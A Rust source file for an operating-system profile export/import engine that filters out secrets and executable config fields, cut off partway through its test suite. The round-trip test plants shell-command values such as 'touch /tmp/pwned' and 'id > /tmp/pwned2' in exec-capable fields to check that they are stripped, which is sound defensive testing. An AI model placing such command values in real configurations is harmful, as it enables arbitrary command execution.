//! Pure-Rust NFUA OS 5.0 "Take Your Home Anywhere" 1-File Portable Profile Engine.
//!
//! Exports, previews, and atomically imports user-facing NFUA OS personality
//! configurations under `<config_root>/nfua/` into a single sanitized JSON snapshot
//! (`NfuaPortableProfile`, `schema_version = 1`), strictly allowlisted to UI/shell
//! configs with zero secrets/tokens/passwords/cookies/SSH keys.

use std::collections::BTreeMap;
use std::env;
use std::fs::{self, File, OpenOptions};
use std::io::{self, Read, Write};
use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
use std::path::{Component, Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};

use nfua_common_rs::config;
use nfua_common_rs::i18n;
use nfua_common_rs::modern_ui::ModernPaletteId;
use nfua_common_rs::paths::{self, InstallKind};
use nfua_common_rs::theme::{self as shell_theme};
use nfua_common_rs::themes_gallery;
use serde::{Deserialize, Serialize};
use serde_json::{json, Map, Value};

use crate::fmt_util;
use crate::safety;

pub const SCHEMA_VERSION: u32 = 1;
pub const MAX_PROFILE_BYTES: u64 = 16 * 1024 * 1024;
pub const RELOAD_DAEMONS: &[&str] = &[
    "nfua-desktop",
    "nfua-taskbar",
    "nfua-startmenu",
    "nfua-wm",
];

static BAK_TMP_SEQ: AtomicU64 = AtomicU64::new(0);

/// Strict allowlist of user-facing NFUA OS personality JSON files under `<config_root>/nfua/`.
///
/// Secrets, keyrings, tokens, passwords, SSH keys, browser cookies, calendar URLs, and
/// backup repository credentials are intentionally excluded by design.
pub const ALLOWLISTED_CONFIGS: &[&str] = &[
    "shell/theme.json",
    "shell/fonts.json",
    "shell/font-roles.json",
    "shell/region.json",
    "shell/scale.json",
    "frames/config.json",
    "desktop/config.json",
    "taskbar/config.json",
    "startmenu/config.json",
    "startmenu/pins.json",
    "wm/config.json",
    "wm/window-memory.json",
    "locale.json",
    "keyboard.json",
    "region.json",
    "session/keyboard.json",
    "session/hotkeys.json",
    "keybinder/bindings.json",
    "keybinder/config.json",
    "keybinder/remaps.json",
    "keybinder/look.json",
    "window-memory/spots.json",
    "display-sync.json",
    "settings/display-sync.json",
];

/// Executable config sections that must be stripped from exported/imported community profiles.
pub const EXECUTABLE_SECTIONS: &[&str] = &[
    "session/hotkeys.json",
    "keybinder/bindings.json",
    "keybinder/remaps.json",
];

/// Executable shell-command keys inside `desktop/config.json` (`nfua-desktop` runs `sh -c` on them).
const DESKTOP_EXEC_KEYS: &[&str] = &["middle_click", "display_settings"];

const SENSITIVE_KEYS: &[&str] = &[
    "password",
    "passwd",
    "secret",
    "client_secret",
    "token",
    "access_token",
    "refresh_token",
    "api_key",
    "private_key",
    "cookie",
    "cookies",
    "session_cookie",
    "auth_token",
    "authorization",
    "bearer",
];

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProfileSummary {
    pub schema_version: u32,
    pub exported_at: String,
    pub theme_name: String,
    pub theme_mode: String,
    pub ui_style: String,
    pub accent: String,
    pub language: String,
    pub language_code: String,
    pub wallpaper_mode: String,
    pub section_count: usize,
    pub sections: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct NfuaPortableProfile {
    pub schema_version: u32,
    pub exported_at: String,
    pub summary: ProfileSummary,
    pub configs: BTreeMap<String, Value>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProfileImportReport {
    pub schema_version: u32,
    pub imported_at: String,
    pub applied_sections: Vec<String>,
    pub applied_count: usize,
    pub backed_up_sections: Vec<String>,
    pub backup_files: Vec<String>,
    pub reloaded_daemons: Vec<String>,
    pub summary: ProfileSummary,
}

fn is_sensitive_key(k: &str) -> bool {
    let lower = k.trim().to_ascii_lowercase();
    if SENSITIVE_KEYS.contains(&lower.as_str()) {
        return true;
    }
    if matches!(
        lower.as_str(),
        "keyboard" | "keyboard_layout" | "keymap" | "key_repeat" | "key_delay"
    ) {
        return false;
    }
    const SENSITIVE_SUBSTRS: &[&str] = &[
        "token",
        "password",
        "passwd",
        "secret",
        "key",
        "cookie",
        "authorization",
        "bearer",
        "credential",
    ];
    SENSITIVE_SUBSTRS.iter().any(|pat| lower.contains(pat))
}

fn is_sensitive_value(s: &str) -> bool {
    let lower = s.trim().to_ascii_lowercase();
    lower.starts_with("bearer ")
        || lower.starts_with("authorization:")
        || lower.contains("bearer ")
        || lower.contains("-----begin ")
}

fn strip_desktop_exec_fields(val: &mut Value) {
    match val {
        Value::Object(map) => {
            let drop_keys: Vec<String> = map
                .keys()
                .filter(|k| {
                    let tail = k.rsplit('.').next().unwrap_or(k.as_str());
                    DESKTOP_EXEC_KEYS.contains(&tail)
                })
                .cloned()
                .collect();
            for k in drop_keys {
                map.remove(&k);
            }
            for child in map.values_mut() {
                strip_desktop_exec_fields(child);
            }
        }
        Value::Array(arr) => {
            for item in arr {
                strip_desktop_exec_fields(item);
            }
        }
        _ => {}
    }
}

/// Strip executable sections and command fields from profile configs so imported community
/// profiles can never execute arbitrary shell commands or keybindings.
fn strip_executable_from_section(section: &str, val: &mut Value) -> bool {
    if EXECUTABLE_SECTIONS.contains(&section) {
        return false;
    }
    if section == "desktop/config.json" {
        strip_desktop_exec_fields(val);
    }
    true
}

/// Validate a section key from a portable profile against traversal, absolute paths,
/// invalid characters, and the strict personality config allowlist.
pub fn validate_section_key(key: &str) -> Result<(), String> {
    if key.is_empty() {
        return Err("empty config section key".to_string());
    }
    if key.contains('\0') || key.contains('\\') {
        return Err(format!("invalid character in config section key: {key:?}"));
    }
    if key.starts_with('/') {
        return Err(format!(
            "absolute path is not allowed in config section key: {key:?}"
        ));
    }
    for comp in Path::new(key).components() {
        match comp {
            Component::Normal(_) => {}
            Component::ParentDir
            | Component::CurDir
            | Component::RootDir
            | Component::Prefix(_) => {
                return Err(format!(
                    "path traversal or invalid component in config section key: {key:?}"
                ));
            }
        }
    }
    if !ALLOWLISTED_CONFIGS.contains(&key) {
        return Err(format!(
            "config section {key:?} is not in the NFUA OS personality allowlist"
        ));
    }
    Ok(())
}

fn validate_json_strings(val: &Value) -> Result<(), String> {
    match val {
        Value::String(s) => {
            if s.contains('\0') {
                return Err("config string value contains NUL byte".to_string());
            }
            Ok(())
        }
        Value::Array(arr) => {
            for item in arr {
                validate_json_strings(item)?;
            }
            Ok(())
        }
        Value::Object(map) => {
            for (k, v) in map {
                if k.contains('\0') {
                    return Err("config object key contains NUL byte".to_string());
                }
                validate_json_strings(v)?;
            }
            Ok(())
        }
        _ => Ok(()),
    }
}

fn clean_home_prefixes(home_dir: &Path) -> Vec<String> {
    let mut list: Vec<String> = Vec::new();
    let mut push_cand = |p: &Path| {
        let s = p.to_string_lossy().trim_end_matches('/').to_string();
        if !s.is_empty() && s != "/" && !list.contains(&s) {
            list.push(s);
        }
    };
    push_cand(home_dir);
    let lenient = safety::realpath_lenient(home_dir);
    push_cand(&lenient);
    if let Ok(canon) = fs::canonicalize(home_dir) {
        push_cand(&canon);
    }
    list.sort_by_key(|a| std::cmp::Reverse(a.len()));
    list
}

fn sanitize_value_for_export(val: &mut Value, home_prefixes: &[String]) {
    match val {
        Value::String(s) => {
            if is_sensitive_value(s) {
                s.clear();
                return;
            }
            for hp in home_prefixes {
                if s == hp {
                    *s = "~".to_string();
                    break;
                }
                if let Some(rest) = s.strip_prefix(hp.as_str()) {
                    if rest.starts_with('/') {
                        *s = format!("~{rest}");
                        break;
                    }
                }
            }
        }
        Value::Array(arr) => {
            for item in arr {
                sanitize_value_for_export(item, home_prefixes);
            }
        }
        Value::Object(map) => {
            let drop_keys: Vec<String> = map
                .iter()
                .filter(|(k, v)| {
                    is_sensitive_key(k) || v.as_str().is_some_and(is_sensitive_value)
                })
                .map(|(k, _)| k.clone())
                .collect();
            for k in drop_keys {
                map.remove(&k);
            }
            for v in map.values_mut() {
                sanitize_value_for_export(v, home_prefixes);
            }
        }
        _ => {}
    }
}

fn expand_value_for_import(val: &mut Value, home_dir: &Path) {
    let home_clean = home_dir.to_string_lossy().trim_end_matches('/').to_string();
    fn rec(v: &mut Value, home_clean: &str) {
        match v {
            Value::String(s) => {
                if s == "~" {
                    *s = if home_clean.is_empty() {
                        "/".to_string()
                    } else {
                        home_clean.to_string()
                    };
                } else if let Some(rest) = s.strip_prefix("~/") {
                    *s = if home_clean.is_empty() {
                        format!("/{rest}")
                    } else {
                        format!("{home_clean}/{rest}")
                    };
                }
            }
            Value::Array(arr) => {
                for item in arr {
                    rec(item, home_clean);
                }
            }
            Value::Object(map) => {
                let drop_keys: Vec<String> = map
                    .keys()
                    .filter(|k| is_sensitive_key(k))
                    .cloned()
                    .collect();
                for k in drop_keys {
                    map.remove(&k);
                }
                for child in map.values_mut() {
                    rec(child, home_clean);
                }
            }
            _ => {}
        }
    }
    rec(val, &home_clean);
}

fn ensure_no_symlinks_under(root: &Path, rel: &str) -> Result<(), String> {
    if let Ok(meta) = fs::symlink_metadata(root) {
        if meta.file_type().is_symlink() {
            return Err(format!("refusing symlink config root: {}", root.display()));
        }
    }
    let mut cur = root.to_path_buf();
    for comp in Path::new(rel).components() {
        if let Component::Normal(part) = comp {
            cur.push(part);
            if let Ok(meta) = fs::symlink_metadata(&cur) {
                if meta.file_type().is_symlink() {
                    return Err(format!(
                        "refusing symlink inside NFUA config tree: {}",
                        cur.display()
                    ));
                }
            }
        }
    }
    Ok(())
}

fn get_dotted_str<'a>(obj: &'a Map<String, Value>, dotted: &str) -> Option<&'a str> {
    if let Some(direct) = obj.get(dotted).and_then(Value::as_str) {
        return Some(direct);
    }
    config::get_in(obj, dotted).and_then(Value::as_str)
}

fn capitalize_word(s: &str) -> String {
    let mut chars = s.chars();
    match chars.next() {
        Some(c) => format!("{}{}", c.to_ascii_uppercase(), chars.as_str()),
        None => String::new(),
    }
}

/// Build a structured [`ProfileSummary`] directly from validated config contents.
pub fn summarize_configs(
    configs: &BTreeMap<String, Value>,
    exported_at: &str,
    schema_version: u32,
) -> ProfileSummary {
    let theme_obj = configs.get("shell/theme.json").and_then(Value::as_object);
    let theme_mode = theme_obj
        .and_then(|m| {
            m.get("apps")
                .or_else(|| m.get("mode"))
                .or_else(|| m.get("shell"))
                .and_then(Value::as_str)
        })
        .map(|s| {
            if s.eq_ignore_ascii_case("light") {
                "light".to_string()
            } else {
                "dark".to_string()
            }
        })
        .unwrap_or_else(|| "dark".to_string());

    let ui_style = theme_obj
        .and_then(|m| m.get("ui_style").and_then(Value::as_str))
        .and_then(shell_theme::UiStyle::from_str_opt)
        .unwrap_or(shell_theme::UiStyle::Classic)
        .as_str()
        .to_string();

    let accent = theme_obj
        .and_then(|m| m.get("accent").and_then(Value::as_str))
        .and_then(shell_theme::parse_hex)
        .unwrap_or_else(|| shell_theme::DEFAULT_ACCENT.to_string());

    let theme_name = if let Some(preset_id) = theme_obj
        .and_then(|m| m.get("active_preset"))
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        themes_gallery::find_theme(preset_id)
            .map(|p| p.name.to_string())
            .unwrap_or_else(|| preset_id.to_string())
    } else if let Some(mp) = theme_obj
        .and_then(|m| m.get("modern_palette"))
        .and_then(Value::as_str)
        .and_then(ModernPaletteId::from_str_opt)
    {
        format!("{} ({})", mp.display_name(), capitalize_word(&theme_mode))
    } else if theme_mode == "light" {
        "NFUA Light".to_string()
    } else {
        "NFUA Dark".to_string()
    };

    let raw_lang = configs
        .get("locale.json")
        .and_then(Value::as_object)
        .and_then(|m| {
            m.get("locale")
                .or_else(|| m.get("language"))
                .or_else(|| m.get("code"))
                .and_then(Value::as_str)
        })
        .or_else(|| {
            configs
                .get("shell/region.json")
                .or_else(|| configs.get("region.json"))
                .and_then(Value::as_object)
                .and_then(|m| m.get("display_language").and_then(Value::as_str))
        })
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("en");

    let (language, language_code) = if let Some(meta) = i18n::try_resolve_locale(raw_lang) {
        (
            format!("{} ({})", meta.english_name, meta.code),
            meta.code.to_string(),
        )
    } else {
        (raw_lang.to_string(), raw_lang.to_string())
    };

    let wallpaper_mode = configs
        .get("desktop/config.json")
        .and_then(Value::as_object)
        .map(|d| {
            let mode = get_dotted_str(d, "wallpaper.mode")
                .unwrap_or("")
                .trim()
                .to_ascii_lowercase();
            let live = get_dotted_str(d, "wallpaper.live").unwrap_or("").trim();
            let live_color = get_dotted_str(d, "wallpaper.live_color")
                .unwrap_or("")
                .trim();
            let color = get_dotted_str(d, "wallpaper.color").unwrap_or("").trim();

            if mode == "live" || (mode.is_empty() && !live.is_empty() && live != "off") {
                if !live.is_empty() && live != "off" {
                    if !live_color.is_empty() && live_color != "default" {
                        format!("live ({live} · {live_color})")
                    } else {
                        format!("live ({live})")
                    }
                } else {
                    "live".to_string()
                }
            } else if mode == "picture" {
                "picture".to_string()
            } else if mode == "color" {
                if !color.is_empty() {
                    format!("color ({color})")
                } else {
                    "color".to_string()
                }
            } else if !mode.is_empty() {
                mode
            } else {
                "default".to_string()
            }
        })
        .unwrap_or_else(|| "default".to_string());

    let sections: Vec<String> = configs.keys().cloned().collect();
    let section_count = sections.len();

    ProfileSummary {
        schema_version,
        exported_at: exported_at.to_string(),
        theme_name,
        theme_mode,
        ui_style,
        accent,
        language,
        language_code,
        wallpaper_mode,
        section_count,
        sections,
    }
}

fn collect_configs(config_root: &Path, home_dir: &Path) -> BTreeMap<String, Value> {
    let nfua_root = config_root.join("nfua");
    let prefixes = clean_home_prefixes(home_dir);
    let mut configs = BTreeMap::new();

    for &rel in ALLOWLISTED_CONFIGS {
        if EXECUTABLE_SECTIONS.contains(&rel) {
            continue;
        }
        let path = nfua_root.join(rel);
        if ensure_no_symlinks_under(&nfua_root, rel).is_err() {
            continue;
        }
        let Ok(mut file) = OpenOptions::new()
            .read(true)
            .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK)
            .open(&path)
        else {
            continue;
        };
        let Ok(meta) = file.metadata() else {
            continue;
        };
        if !meta.is_file() || meta.len() > MAX_PROFILE_BYTES {
            continue;
        }
        let mut raw = String::new();
        if std::io::Read::by_ref(&mut file)
            .take(MAX_PROFILE_BYTES + 1)
            .read_to_string(&mut raw)
            .is_err()
        {
            continue;
        }
        let trimmed = raw.trim();
        if trimmed.is_empty() {
            continue;
        }
        let Ok(mut val) = serde_json::from_str::<Value>(trimmed) else {
            continue;
        };
        if !strip_executable_from_section(rel, &mut val) {
            continue;
        }
        sanitize_value_for_export(&mut val, &prefixes);
        configs.insert(rel.to_string(), val);
    }

    configs
}

/// Inspect the local NFUA OS config tree and return a live [`ProfileSummary`]
/// (zero filesystem writes; safe for UI display and read-only checks).
pub fn inspect_local_profile(config_root: &Path, home_dir: &Path) -> ProfileSummary {
    let configs = collect_configs(config_root, home_dir);
    summarize_configs(&configs, "", SCHEMA_VERSION)
}

/// Export all allowlisted NFUA OS personality configs under `<config_root>/nfua/`
/// into a single sanitized portable JSON profile at `out_path`.
pub fn export_profile_from(
    config_root: &Path,
    home_dir: &Path,
    out_path: &Path,
) -> Result<ProfileSummary, String> {
    safety::check_write(out_path)?;
    if out_path.is_dir() {
        return Err(format!(
            "export destination is a directory: {}",
            out_path.display()
        ));
    }
    if let Ok(meta) = fs::symlink_metadata(out_path) {
        if meta.file_type().is_symlink() {
            return Err(format!(
                "refusing to write profile through symlink: {}",
                out_path.display()
            ));
        }
    }

    let configs = collect_configs(config_root, home_dir);
    let exported_at = fmt_util::fmt_iso_seconds(fmt_util::now_unix());
    let summary = summarize_configs(&configs, &exported_at, SCHEMA_VERSION);
    let profile = NfuaPortableProfile {
        schema_version: SCHEMA_VERSION,
        exported_at,
        summary: summary.clone(),
        configs,
    };

    let mut text = serde_json::to_string_pretty(&profile)
        .map_err(|e| format!("serialize portable profile: {e}"))?;
    text.push('\n');
    config::atomic_write_text(out_path, &text)
        .map_err(|e| format!("write {}: {e}", out_path.display()))?;
    Ok(summary)
}

fn parse_and_validate_profile(in_path: &Path) -> Result<NfuaPortableProfile, String> {
    let mut file = OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK)
        .open(in_path)
        .map_err(|e| format!("cannot read {}: {e}", in_path.display()))?;
    let meta = file
        .metadata()
        .map_err(|e| format!("cannot read {}: {e}", in_path.display()))?;
    if !meta.is_file() {
        return Err(format!("not a regular file: {}", in_path.display()));
    }
    if meta.len() > MAX_PROFILE_BYTES {
        return Err(format!(
            "profile file {} exceeds maximum size ({} bytes)",
            in_path.display(),
            MAX_PROFILE_BYTES
        ));
    }

    let mut raw_bytes = Vec::new();
    std::io::Read::by_ref(&mut file)
        .take(MAX_PROFILE_BYTES + 1)
        .read_to_end(&mut raw_bytes)
        .map_err(|e| format!("cannot read {}: {e}", in_path.display()))?;
    if raw_bytes.len() as u64 > MAX_PROFILE_BYTES {
        return Err(format!(
            "profile file {} exceeds maximum size ({} bytes)",
            in_path.display(),
            MAX_PROFILE_BYTES
        ));
    }
    let raw = String::from_utf8(raw_bytes)
        .map_err(|e| format!("profile file {} is not valid UTF-8: {e}", in_path.display()))?;
    let root: Value = serde_json::from_str(&raw)
        .map_err(|e| format!("malformed profile JSON in {}: {e}", in_path.display()))?;
    let obj = root
        .as_object()
        .ok_or_else(|| "profile JSON root must be an object".to_string())?;

    let ver = obj
        .get("schema_version")
        .and_then(Value::as_u64)
        .ok_or_else(|| "missing or invalid schema_version".to_string())?;
    if ver != u64::from(SCHEMA_VERSION) {
        return Err(format!(
            "unsupported profile schema_version {ver} (expected {SCHEMA_VERSION})"
        ));
    }

    let exported_at = match obj.get("exported_at") {
        Some(Value::String(s)) => s.clone(),
        Some(_) => return Err("invalid exported_at field (expected string)".to_string()),
        None => String::new(),
    };

    let cfg_obj = obj
        .get("configs")
        .and_then(Value::as_object)
        .ok_or_else(|| "missing or invalid configs object".to_string())?;

    let mut configs = BTreeMap::new();
    for (k, v) in cfg_obj {
        validate_section_key(k)?;
        validate_json_strings(v)?;
        let mut clean = v.clone();
        if strip_executable_from_section(k, &mut clean) {
            configs.insert(k.clone(), clean);
        }
    }

    let summary = summarize_configs(&configs, &exported_at, SCHEMA_VERSION);
    Ok(NfuaPortableProfile {
        schema_version: SCHEMA_VERSION,
        exported_at,
        summary,
        configs,
    })
}

/// Inspect and validate a portable profile file without modifying anything on disk.
pub fn preview_profile(in_path: &Path) -> Result<ProfileSummary, String> {
    let profile = parse_and_validate_profile(in_path)?;
    Ok(profile.summary)
}

/// Simulate an import without touching disk, returning a JSON plan of changes.
pub fn dry_run_import_plan(
    in_path: &Path,
    config_root: &Path,
    home_dir: &Path,
) -> Result<Value, String> {
    let mut profile = parse_and_validate_profile(in_path)?;
    let nfua_root = config_root.join("nfua");
    let mut would_create: Vec<String> = Vec::new();
    let mut would_overwrite_with_bak: Vec<String> = Vec::new();

    for (rel, val) in &mut profile.configs {
        if !strip_executable_from_section(rel, val) {
            continue;
        }
        expand_value_for_import(val, home_dir);
        let dst = nfua_root.join(rel);
        if fs::symlink_metadata(&dst).is_ok() {
            would_overwrite_with_bak.push(rel.clone());
        } else {
            would_create.push(rel.clone());
        }
    }

    Ok(json!({
        "done": false,
        "dry_run": true,
        "valid": true,
        "target_config_root": nfua_root.display().to_string(),
        "target_home": home_dir.display().to_string(),
        "would_create": would_create,
        "would_overwrite_with_bak": would_overwrite_with_bak,
        "summary": profile.summary,
    }))
}

fn atomic_write_bytes(path: &Path, data: &[u8], mode: u32) -> io::Result<()> {
    let folder = path.parent().unwrap_or_else(|| Path::new("."));
    fs::create_dir_all(folder)?;
    let base = path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("cfg");
    let pid = std::process::id();
    let seq = BAK_TMP_SEQ.fetch_add(1, Ordering::Relaxed);
    let tmp = folder.join(format!(".{base}.tmp.{pid}.{seq}"));

    let res = (|| -> io::Result<()> {
        let mut f = OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o600)
            .open(&tmp)?;
        f.write_all(data)?;
        f.sync_all()?;
        drop(f);
        fs::set_permissions(&tmp, fs::Permissions::from_mode(mode))?;
        fs::rename(&tmp, path)?;
        Ok(())
    })();

    if let Err(e) = res {
        let _ = fs::remove_file(&tmp);
        return Err(e);
    }
    if let Ok(dir) = File::open(folder) {
        let _ = dir.sync_all();
    }
    Ok(())
}

/// Validate and atomically import a portable profile into `<config_root>/nfua/`,
/// expanding `~/` to `home_dir` and creating atomic `.bak` backups of any
/// overwritten config files so every import is 100% reversible.
pub fn import_profile_into(
    in_path: &Path,
    config_root: &Path,
    home_dir: &Path,
) -> Result<ProfileImportReport, String> {
    let mut profile = parse_and_validate_profile(in_path)?;
    let nfua_root = config_root.join("nfua");

    // Pre-flight checks before writing anything (all-or-nothing safety).
    safety::check_write(&nfua_root)?;
    for rel in profile.configs.keys() {
        ensure_no_symlinks_under(&nfua_root, rel)?;
        let dst = nfua_root.join(rel);
        safety::check_write(&dst)?;
        if fs::symlink_metadata(&dst).is_ok() {
            let bak = PathBuf::from(format!("{}.bak", dst.display()));
            safety::check_write(&bak)?;
            if fs::symlink_metadata(&bak)
                .map(|m| m.file_type().is_symlink())
                .unwrap_or(false)
            {
                return Err(format!("refusing symlink backup path: {}", bak.display()));
            }
        }
    }

    fs::create_dir_all(&nfua_root)
        .map_err(|e| format!("create {}: {e}", nfua_root.display()))?;

    let mut applied_sections = Vec::new();
    let mut backed_up_sections = Vec::new();
    let mut backup_files = Vec::new();

    for (rel, val) in &mut profile.configs {
        if !strip_executable_from_section(rel, val) {
            continue;
        }
        expand_value_for_import(val, home_dir);
        let dst = nfua_root.join(rel);
        if let Some(parent) = dst.parent() {
            fs::create_dir_all(parent)
                .map_err(|e| format!("create {}: {e}", parent.display()))?;
        }

        if let Ok(meta) = fs::symlink_metadata(&dst) {
            if !meta.is_file() {
                return Err(format!(
                    "destination exists and is not a regular file: {}",
                    dst.display()
                ));
            }
            let prev = fs::read(&dst)
                .map_err(|e| format!("read existing {}: {e}", dst.display()))?;
            let mode = meta.permissions().mode() & 0o7777;
            let bak = PathBuf::from(format!("{}.bak", dst.display()));
            atomic_write_bytes(&bak, &prev, mode)
                .map_err(|e| format!("write backup {}: {e}", bak.display()))?;
            backed_up_sections.push(rel.clone());
            backup_files.push(bak.display().to_string());
        }

        let mut text = serde_json::to_string_pretty(val)
            .map_err(|e| format!("serialize {rel}: {e}"))?;
        text.push('\n');
        config::atomic_write_text(&dst, &text)
            .map_err(|e| format!("write {}: {e}", dst.display()))?;
        applied_sections.push(rel.clone());
    }

    let imported_at = fmt_util::fmt_iso_seconds(fmt_util::now_unix());
    let applied_count = applied_sections.len();

    Ok(ProfileImportReport {
        schema_version: SCHEMA_VERSION,
        imported_at,
        applied_sections,
        applied_count,
        backed_up_sections,
        backup_files,
        reloaded_daemons: Vec::new(),
        summary: profile.summary,
    })
}

fn find_daemon_bin(applet: &str) -> Option<PathBuf> {
    let home = paths::home_dir();
    let user_cand = home.join(".local").join("bin").join(applet);
    let sys_cand = PathBuf::from("/usr/bin").join(applet);
    let kind = paths::install_kind();

    let check_path = |out: &mut Vec<PathBuf>| {
        if let Some(pv) = env::var_os("PATH") {
            for dir in env::split_paths(&pv) {
                out.push(dir.join(applet));
            }
        }
    };

    let mut cands = Vec::new();
    if kind == InstallKind::System {
        cands.push(sys_cand);
        check_path(&mut cands);
        cands.push(user_cand);
    } else {
        cands.push(user_cand);
        check_path(&mut cands);
        cands.push(sys_cand);
    }

    cands.into_iter().find(|p| p.is_file())
}

/// Send clean non-blocking `--reload` notifications to running shell daemons when
/// operating inside a live desktop session (strictly skipped under tests, harnesses,
/// `CLAUDE*`/agent sessions, or without `$DISPLAY`).
pub fn notify_shell_reload() -> Vec<String> {
    if cfg!(test)
        || safety::in_harness()
        || safety::in_agent_session()
        || env::var("DISPLAY").map(|d| d.is_empty()).unwrap_or(true)
    {
        return Vec::new();
    }

    let mut reloaded = Vec::new();
    for &daemon in RELOAD_DAEMONS {
        let Some(bin) = find_daemon_bin(daemon) else {
            continue;
        };
        let mut cmd = Command::new(&bin);
        cmd.arg("--reload")
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null());
        if paths::spawn_reaped(&mut cmd).is_ok() {
            reloaded.push(daemon.to_string());
        }
    }
    reloaded
}

#[cfg(test)]
mod tests {
    use super::*;

    struct TempEnv {
        root: PathBuf,
    }

    impl TempEnv {
        fn new(tag: &str) -> Self {
            static SEQ: AtomicU64 = AtomicU64::new(1);
            let dir = env::temp_dir().join(format!(
                "nfua-profile-sync-test-{tag}-{}-{}",
                std::process::id(),
                SEQ.fetch_add(1, Ordering::Relaxed)
            ));
            let _ = fs::remove_dir_all(&dir);
            fs::create_dir_all(&dir).unwrap();
            Self { root: dir }
        }
    }

    impl Drop for TempEnv {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.root);
        }
    }

    fn write_json(path: &Path, v: &Value) {
        if let Some(p) = path.parent() {
            fs::create_dir_all(p).unwrap();
        }
        fs::write(path, serde_json::to_string_pretty(v).unwrap()).unwrap();
    }

    #[test]
    fn round_trip_export_sanitize_inspect_and_import_new_home() {
        let env = TempEnv::new("roundtrip");
        let home_a = env.root.join("home/alice");
        let cfg_a = home_a.join(".config");
        let home_b = env.root.join("home/bob");
        let cfg_b = home_b.join(".config");
        fs::create_dir_all(&cfg_a).unwrap();
        fs::create_dir_all(&cfg_b).unwrap();

        let nfua_a = cfg_a.join("nfua");
        write_json(
            &nfua_a.join("shell/theme.json"),
            &json!({
                "apps": "light",
                "shell": "light",
                "accent": "#c85a32",
                "ui_style": "modern",
                "active_preset": "warm-cream",
                "modern_colors": {
                    "canvas": "#faf5eb",
                    "card": "#fffdf8",
                    "text": "#2c241e"
                }
            }),
        );
        write_json(
            &nfua_a.join("frames/config.json"),
            &json!({"corner_radius": 12, "button_style": "modern", "title_active": "#f0e7d8"}),
        );
        write_json(
            &nfua_a.join("desktop/config.json"),
            &json!({
                "wallpaper": {
                    "mode": "picture",
                    "image": format!("{}/Pictures/cozy-cabin.png", home_a.display()),
                    "live": "aurora-silk",
                    "live_color": "accent",
                    "speed": 1.0,
                    "fps": 60
                },
                "icons": {"size": "medium", "thumbnails": true},
                "middle_click": "touch /tmp/pwned",
                "display_settings": "id > /tmp/pwned2",
                "extra_non_home": format!("{}2/keep-as-is.png", home_a.display())
            }),
        );
        write_json(
            &nfua_a.join("taskbar/config.json"),
            &json!({
                "alignment": "center",
                "autohide": true,
                "tasks": {"pinned": ["nfua-explorer.desktop", format!("{}/bin/my-app", home_a.display())]},
                "clock": {"seconds": true},
                "colors": {"background": "#efe4d2"}
            }),
        );
        write_json(
            &nfua_a.join("startmenu/config.json"),
            &json!({"layout": "modern"}),
        );
        write_json(
            &nfua_a.join("startmenu/pins.json"),
            &json!(["nfua-settings.desktop", format!("{}/Documents", home_a.display())]),
        );
        write_json(
            &nfua_a.join("wm/config.json"),
            &json!({"window_physics": "springs", "snap": true}),
        );
        write_json(&nfua_a.join("locale.json"), &json!({"locale": "uk"}));
        write_json(
            &nfua_a.join("keyboard.json"),
            &json!({"layouts": "us,ua", "switch": "ctrl_shift_release"}),
        );
        write_json(
            &nfua_a.join("region.json"),
            &json!({"clock": "24", "week_start": "monday"}),
        );
        write_json(
            &nfua_a.join("keybinder/bindings.json"),
            &json!([{"accel": "<Super>t", "cmd": format!("{}/scripts/term.sh", home_a.display())}]),
        );
        write_json(
            &nfua_a.join("keybinder/remaps.json"),
            &json!({"remaps": {"CAPS": "Escape"}}),
        );
        write_json(
            &nfua_a.join("session/hotkeys.json"),
            &json!([{"accel": "<Super>r", "command": "evil-cmd"}]),
        );
        write_json(
            &nfua_a.join("keybinder/config.json"),
            &json!({"enabled": true}),
        );
        write_json(
            &nfua_a.join("window-memory/spots.json"),
            &json!({"nfua-calc": {"x": 100, "y": 100, "w": 420, "h": 540}}),
        );
        write_json(
            &nfua_a.join("display-sync.json"),
            &json!({"enabled": true, "preferred": "HDMI-0"}),
        );

        // Also seed secrets & non-allowlisted files inside <config_root>/nfua/ and <home_a>
        // that MUST NEVER appear in the exported portable profile!
        write_json(
            &nfua_a.join("actioncenter/home-assistant.json"),
            &json!({"token": "super-secret-ha-token"}),
        );
        write_json(
            &nfua_a.join("taskbar/calendars.json"),
            &json!({"url": "https://private.example/secret.ics"}),
        );
        write_json(
            &nfua_a.join("backup/settings.json"),
            &json!({"target": "/mnt/secret-drive"}),
        );
        fs::create_dir_all(home_a.join(".ssh")).unwrap();
        fs::write(home_a.join(".ssh/id_ed25519"), "PRIVATE KEY MATERIAL").unwrap();

        let bundle = env.root.join("my-home.nfua-profile.json");
        let summary = export_profile_from(&cfg_a, &home_a, &bundle).expect("export");
        assert_eq!(summary.schema_version, 1);
        assert_eq!(summary.section_count, 13);
        assert_eq!(summary.theme_name, "Warm Cream");
        assert_eq!(summary.theme_mode, "light");
        assert_eq!(summary.ui_style, "modern");
        assert_eq!(summary.language_code, "uk");
        assert_eq!(summary.language, "Ukrainian (uk)");
        assert_eq!(summary.wallpaper_mode, "picture");

        // Inspect exported bundle directly: alice's absolute $HOME must be sanitized to ~/
        // and secrets + executable command fields MUST NOT exist anywhere in the bundle text!
        let exported_text = fs::read_to_string(&bundle).unwrap();
        assert!(exported_text.contains("~/Pictures/cozy-cabin.png"));
        assert!(exported_text.contains("~/bin/my-app"));
        assert!(exported_text.contains("~/Documents"));
        assert!(!exported_text.contains("scripts/term.sh"));
        assert!(!exported_text.contains("middle_click"));
        assert!(!exported_text.contains("display_settings"));
        assert!(!exported_text.contains("evil-cmd"));
        assert!(!exported_text.contains("keybinder/bindings.json"));
        assert!(!exported_text.contains("keybinder/remaps.json"));
